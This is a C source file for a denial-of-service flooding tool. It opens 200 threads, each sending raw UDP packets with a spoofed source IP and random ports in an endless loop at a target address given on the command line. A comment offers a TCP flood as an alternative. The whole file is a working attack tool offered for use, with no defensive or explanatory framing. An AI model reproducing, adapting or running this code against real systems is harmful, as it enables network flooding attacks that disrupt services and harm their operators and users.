 #include <stdio.h>
 #include <stdlib.h>
 #include <string.h>
 #include <unistd.h>
 #include <pthread.h>
 #include <arpa/inet.h>
 #include <netinet/ip.h>
 #include <netinet/udp.h>
 #include <netinet/tcp.h>
 #include <sys/socket.h>
 #include <net/if.h>
 #include <sys/ioctl.h>
 #include <time.h>
 #include <signal.h>

 #define MAX_THREADS 200
 #define PAYLOAD_SIZE 1400

 volatile sig_atomic_t running = 1;

 void sigint_handler(int signum) {
     running = 0;
     printf("\nAttack stopped.\n");
 }

 unsigned short checksum(unsigned short *ptr, int nbytes) {
     long sum;
     unsigned short oddbyte;
     short answer;

     sum = 0;
     while (nbytes > 1) {
         sum += *ptr++;
         nbytes -= 2;
     }
     if (nbytes == 1) {
         oddbyte = 0;
         *((u_char *)&oddbyte) = *(u_char *)ptr;
         sum += oddbyte;
     }

     sum = (sum >> 16) + (sum & 0xffff);
     sum = sum + (sum >> 16);
     answer = ~sum;
     return (answer);
 }

 void *attack_thread(void *arg) {
     char *target_ip = (char *)arg;
     int sock;
     struct sockaddr_in sin;
     char packet[sizeof(struct iphdr) + sizeof(struct udphdr) + PAYLOAD_SIZE];
     struct iphdr *iph = (struct iphdr *)packet;
     struct udphdr *udph = (struct udphdr *)(packet + sizeof(struct iphdr));
     char *payload = packet + sizeof(struct iphdr) + sizeof(struct udphdr);
     int one = 1;
     const int *val = &one;

     sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
     if (sock < 0) {
         perror("Socket creation failed");
         pthread_exit(NULL);
     }

     if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, val, sizeof(one)) < 0) {
         perror("setsockopt failed");
         close(sock);
         pthread_exit(NULL);
     }

     sin.sin_family = AF_INET;
     sin.sin_port = htons(0); // Random port
     sin.sin_addr.s_addr = inet_addr(target_ip);

     memset(payload, 'A', PAYLOAD_SIZE); // Fill payload

     iph->ihl = 5;
     iph->version = 4;
     iph->tos = 0;
     iph->tot_len = sizeof(struct iphdr) + sizeof(struct udphdr) + PAYLOAD_SIZE;
     iph->id = htonl(rand() % 65535);
     iph->frag_off = 0;
     iph->ttl = 64;
     iph->protocol = IPPROTO_UDP; // or IPPROTO_TCP for TCP flood
     iph->check = 0;
     iph->saddr = inet_addr("192.168.1.100"); // Spoof source IP (change as needed)
     iph->daddr = sin.sin_addr.s_addr;

     udph->source = htons(rand() % 65535);
     udph->dest = htons(rand() % 65535);
     udph->len = htons(sizeof(struct udphdr) + PAYLOAD_SIZE);
     udph->check = 0;

     iph->check = checksum((unsigned short *)packet, iph->tot_len);

     while (running) {
         if (sendto(sock, packet, iph->tot_len, 0, (struct sockaddr *)&sin, sizeof(sin)) < 0) {
             perror("sendto failed");
         }
         usleep(rand() % 5000); // Random delay
     }

     close(sock);
     pthread_exit(NULL);
 }

 int main(int argc, char *argv[]) {
     if (argc != 2) {
         fprintf(stderr, "Usage: %s <target_ip>\n", argv[0]);
         return 1;
     }

     pthread_t threads[MAX_THREADS];
     int i;

     srand(time(NULL));
     signal(SIGINT, sigint_handler);

     for (i = 0; i < MAX_THREADS; i++) {
         if (pthread_create(&threads[i], NULL, attack_thread, argv[1]) != 0) {
             perror("Thread creation failed");
             return 1;
         }
     }

     for (i = 0; i < MAX_THREADS; i++) {
         pthread_join(threads[i], NULL);
     }

     return 0;
 }